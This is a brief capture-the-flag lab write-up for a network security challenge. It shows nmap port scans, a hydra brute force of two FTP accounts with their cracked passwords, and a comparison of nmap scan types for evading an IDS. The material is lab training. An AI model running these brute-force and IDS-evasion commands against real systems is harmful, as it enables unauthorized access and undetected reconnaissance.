Net_Sec_Challenge.md

`10.112.178.115 netsec` to /etc/hosts (as per usual)


`sudo nmap -sS -p- netsec`

| PORT   |   STATE | SERVICE         
|--------|--------|-------------- 
| 22/tcp    | open  | ssh             |
| 80/tcp    | open  | http            |
| 139/tcp   | open  | netbios-ssn     |
| 445/tcp   | open  | microsoft-ds    |
| 8081/tcp  | open  | blackice-icecap |
| 10001/tcp | open  | scp-config      |
| 10121/tcp | open  | unknown         |

`nmap -sC -sV -p22,80,139,445,8081,10001,10121 netsec`

the output is very long and mostly not relevant to this room, but  
we found the ftp server we were looking for and it's version, plus some flags hidden in SSH and HTTP headers


10001/tcp open  scp-config?
10121/tcp open  ftp         vsftpd 3.0.5

we also got 2 ftp usernames, eddie and quinn to bruteforce:

`hydra -L users.txt -P /usr/share/wordlists/rockyou.txt netsec ftp -s 10121`

and we got them both...

```
[DATA] attacking ftp://netsec:10121/
[10121][ftp] host: netsec   login: eddie   password: softball
[10121][ftp] host: netsec   login: quinn   password: cookie
1 of 1 target successfully completed, 2 valid passwords found
```

`ftp eddie@netsec -P 10121` - nothing here  

`ftp quinn@netsec -P 10121` - got the flag

next challenge:

use Nmap to scan 10.112.178.115 (this machine)  
as covertly as possible and avoid being detected by the IDS.

`sudo nmap -sS -p- netsec -T1` - gets detected, even though it never even finished  
`nmap -sT netsec` - quickly detected  
`nmap -sX netsec` - detected (xmas scan)  
`nmap -sF netsec` - detected (FIN scan)  
`nmap -sU netsec` - detected, very slowly though (UDP scan)

`nmap -sN netsec` - undetected (TCP Null scan)

--the end--
